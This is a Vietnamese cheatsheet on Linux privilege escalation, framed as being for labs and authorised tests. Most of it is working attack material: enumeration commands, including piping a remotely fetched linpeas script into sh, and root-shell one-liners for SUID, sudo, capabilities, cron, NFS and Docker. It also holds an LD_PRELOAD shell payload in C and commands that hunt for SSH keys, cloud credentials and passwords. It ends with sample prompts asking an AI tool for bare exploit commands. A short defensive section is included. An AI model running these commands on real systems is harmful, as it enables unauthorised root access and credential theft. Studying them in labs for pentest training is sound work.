# 19 — Cheatsheet Linux privilege escalation (lab / được cấp phép)

## 1. Enum nhanh trên shell yếu

```bash
id; uname -a; cat /etc/os-release; hostname; ip a; sudo -n -l 2>&1
# script tự động (upload nếu có mạng nội bộ, không cần internet)
curl -fsSL http://10.10.10.1/linpeas.sh | sh          # lab network
./LinEnum.sh -s -k keyword -r report ; ./lse.sh -l 2
./pspy64 -pf -i 1000                                    # xem cron/process định kỳ (không cần root)
# tay: user, home, SUID, cron, cap, sudo, writable
cat /etc/passwd | grep -v nologin; ls -la /home /tmp /var/tmp; cat ~/.bash_history 2>/dev/null
find / -perm -4000 -type f 2>/dev/null; find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.*; crontab -l 2>/dev/null; cat /var/spool/cron/crontabs/* 2>/dev/null
sudo -l 2>/dev/null; find / -writable -type d 2>/dev/null | grep -vE '^/(proc|sys|dev)' | head -40
env; cat /proc/self/environ 2>/dev/null | tr '\0' '\n'
```

## 2. Đường leo thang kinh điển

| Vector | Kiểm tra | Khai thác (lab) |
|---|---|---|
| **SUID/SGID** | `find / -perm -4000 -type f` → đối chiếu GTFOBins | `bash -p` nếu SUID bash / `find . -exec /bin/sh -p \; -quit` (SUID find) / `nmap --interactive` (cũ), `vim -c ':!sh'`, `python3 -c 'import os; os.system("/bin/sh")'` |
| **sudo -l** | `sudo -l` → NOPASSWD, wildcard, `(ALL, !root)` | `sudo vim -c ':!/bin/sh'`; `sudo env /bin/sh`; `sudo find / -exec /bin/sh \;`; `sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh`; LD_PRELOAD nếu `env_keep+=LD_PRELOAD` |
| **Capabilities** | `getcap -r /` | `cap_setuid+ep` trên python → `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'`; `cap_dac_read_search` đọc `/etc/shadow` |
| **Cron** | `pspy`, `crontab -l`, `/etc/cron.*`, `/var/spool/cron` | file/script cron world-writable → sửa; PATH hijack nếu cron gọi lệnh không đường dẫn; wildcard tar (checkpoint-action) |
| **PATH** | script gọi lệnh trần + thư mục trước trong PATH writable | đặt binary cùng tên trong thư mục writable |
| **NFS** | `cat /etc/exports` (từ máy tấn công: `showmount -e <ip>`) | `no_root_squash`: mount từ máy attacker, tạo SUID bash `chmod +s` → chạy trên victim |
| **Kernel** | `uname -a`, `searchsploit linux kernel <ver>` | DirtyPipe (5.8–5.16), DirtyCow (cũ), PwnKit (pkexec) — thử trong lab trước khi dùng |
| **Docker/LXD** | `docker ps`, `id` trong group docker, socket `/var/run/docker.sock` | `docker run -v /:/mnt alpine chroot /mnt sh`; LXD container `security.privileged=true` + mount host |
| **Credential sót** | `~/.ssh/id_rsa`, `~/.aws/credentials`, `*.git-credentials`, config DB, `/var/backups`, `/opt` | dùng key/config tìm được; grep `password` toàn ổ: `grep -rIl 'pass' /var /opt /srv 2>/dev/null` |
| **Writable service** | systemd unit/path writable, `.service` trong `/etc/systemd/system` | sửa `ExecStart` → chờ reload/reboot; `systemctl edit` nếu có quyền |
| **Logrotate** | `/etc/logrotate.d/*` writable hoặc script | `postrotate` chạy root; hoặc `/var/log` writable + logrotate `su` |
| **Python/Node module** | thư mục site-packages/global node_modules world-writable | thêm `sitecustomize.py` / module `os.py` shim |

## 3. Sudo env đặc biệt

```bash
sudo -l    # để ý: env_keep += LD_PRELOAD / LD_LIBRARY_PATH, SETENV, NOPASSWD: /bin/less, !root
# LD_PRELOAD
cat > /tmp/x.c <<'EOF'
#include <stdio.h>
__attribute__((constructor)) void p(){ setgid(0); setuid(0); system("/bin/sh"); }
EOF
gcc -fPIC -shared -o /tmp/x.so /tmp/x.c
sudo LD_PRELOAD=/tmp/x.so <allowed_cmd>
# wildcard sudo: sudo /bin/cat /var/log/*  -> tạo file tên '/var/log/../../tmp/x'? không — dùng wildcard inject '--role=...' nếu lệnh nhận option
```

- GTFOBins tra nhanh: `curl -s https://gtfobins.github.io/gtfobins/<bin>/ | grep -i sudo -A2`.

## 4. Tools & labs

- **Tools:** linpeas, LinEnum, lse, pspy, linux-exploit-suggester, searchsploit, GTFOBins, PEASS-ng, traitor, metasploit (chỉ lab).
- **Labs:** TryHackMe (Linux privesc path), HackTheBox retired Linux boxes, VulnHub (Kioptrix, Bob, Stapler), OverTheWire, pwn.college.

## 5. Phòng thủ

1. Patch kernel + package; kiểm SUID baseline định kỳ: `find / -perm -4000` ghi lại allowlist.
2. Nguyên tắc least privilege: `sudoers` không wildcard/NOPASSWD tràn lan; không `env_keep=LD_PRELOAD`; dùng `sudo -l` audit.
3. Capabilities allowlist; loại bỏ cap không dùng; container không `privileged`, không mount docker.sock bừa.
4. Quyền file: `/etc/cron.*`, systemd unit, `/opt` script chỉ root; NFS `root_squash`; không export rộng.
5. Secrets: không để key trong home/plain text; dùng SSH key có passphrase + agent, vault; rotate.
6. Giám sát: auditd `execve` của user lạ, phát hiện `pspy`-like? không — alert bất thường: process mới chạy từ `/tmp`, file SUID mới, sửa crontab/systemd, login ngoài giờ.
7. Egress: chặn internet từ server chỉ cho phép model/allowlist — nhiều payload privesc cần tải từ ngoài (lưu ý khi pentest).

## 6. Prompt mẫu cho GAUGE

```
Mình có shell user www-data trên lab, chưa root. Viết checklist bash tự động:
id, uname, sudo -l, find SUID/SGID/capabilities, cron, thư mục writable,
lưu output ra /tmp/enum.txt. Kết thúc bằng lệnh gợi ý đường leo thang phù hợp.
```

```
Từ output linpeas, tôi thấy SUID /usr/bin/find và sudo NOPASSWD: /usr/bin/vim.
Viết từng lệnh khai thác cụ thể, kèm lệnh kiểm tra đã root, không giải thích.
```
